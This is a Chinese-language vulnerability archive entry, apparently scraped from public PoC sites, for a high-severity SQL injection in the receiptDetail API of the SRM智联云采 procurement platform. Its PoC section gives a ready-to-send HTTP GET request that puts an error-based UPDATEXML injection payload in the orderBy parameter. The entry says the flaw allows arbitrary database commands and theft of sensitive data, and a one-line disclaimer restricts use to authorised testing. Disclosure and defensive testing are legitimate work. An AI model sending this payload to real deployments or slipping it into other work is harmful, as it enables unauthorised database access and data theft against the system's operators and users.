---
title: SRM智联云采系统 receiptDetail 存在sql注入
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: SRM智联云采系统
published: '2024-11-20'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8482.html
biupoc_url: https://poc.biu.life/ti/YqkO4m6kwC4ZrKDw9MPvgL7t7CJ2aKmjbMHsg-HUns_kFSrIsgx0NkfZ_WqtCbJ8nUQX00ZPRD8BOumpg4D1AyvfScSawl5xHvueo6qz
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://ddpoc.com/DVB-2024-8482.html
- https://cn-sec.com/archives/3436436.html
- https://blog.csdn.net/2303_77176437/article/details/143978513
- https://cn-sec.com/archives/3435437.html
- https://cn-sec.com/archives/3466534.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# SRM智联云采系统 receiptDetail 存在sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YqkO4m6kwC4ZrKDw9MPvgL7t7CJ2aKmjbMHsg-HUns_kFSrIsgx0NkfZ_WqtCbJ8nUQX00ZPRD8BOumpg4D1AyvfScSawl5xHvueo6qz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：SRM智联云采系统
- **收录日期**：2024-11-20
- **PoC 状态**：Public

## 描述

智联云采是一款针对企业供应链管理难题及智能化转型升级需求而设计的解决方案，针对企业供应链管理难题，及智能化转型升级需求，智联云采依托人工智能、物联网、大数据、云等技术，通过软硬件系统化方案，帮助企业实现供应商关系管理和采购线上化、移动化、智能化，提升采购和协同效率，进而规避供需风险，强化供应链整合能力，构建企业利益共同体。该漏洞可以进行SQL注入，执行任何数据库命令，获取敏感信息

## PoC

```http
GET /adpweb/api/srm/delivery/receiptDetail?orderBy=%28UPDATEXML%288058%2CCONCAT('1',CONCAT('euzmzzgonz',%20'-'),%20'wvgccfjtpe')%2C3521%29%29 HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Cookie: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.106 Safari/537.36
```

独立文件：[`pocs/2024/2024_srm智联云采系统-receiptdetail-存在sql注入.http`](../../pocs/2024/2024_srm智联云采系统-receiptdetail-存在sql注入.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8482.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/mashiro_hibiki/article/details/144032790
- https://ddpoc.com/DVB-2024-8482.html
- https://cn-sec.com/archives/3436436.html
- https://blog.csdn.net/2303_77176437/article/details/143978513
- https://cn-sec.com/archives/3435437.html
- https://cn-sec.com/archives/3466534.html
- https://github.com/adysec/POC/blob/main/wpoc/%E6%99%BA%E4%BA%92%E8%81%94%E7%A7%91%E6%8A%80%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8/SRM%E6%99%BA%E8%81%94%E4%BA%91%E9%87%87%E7%B3%BB%E7%BB%9FreceiptDetail%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
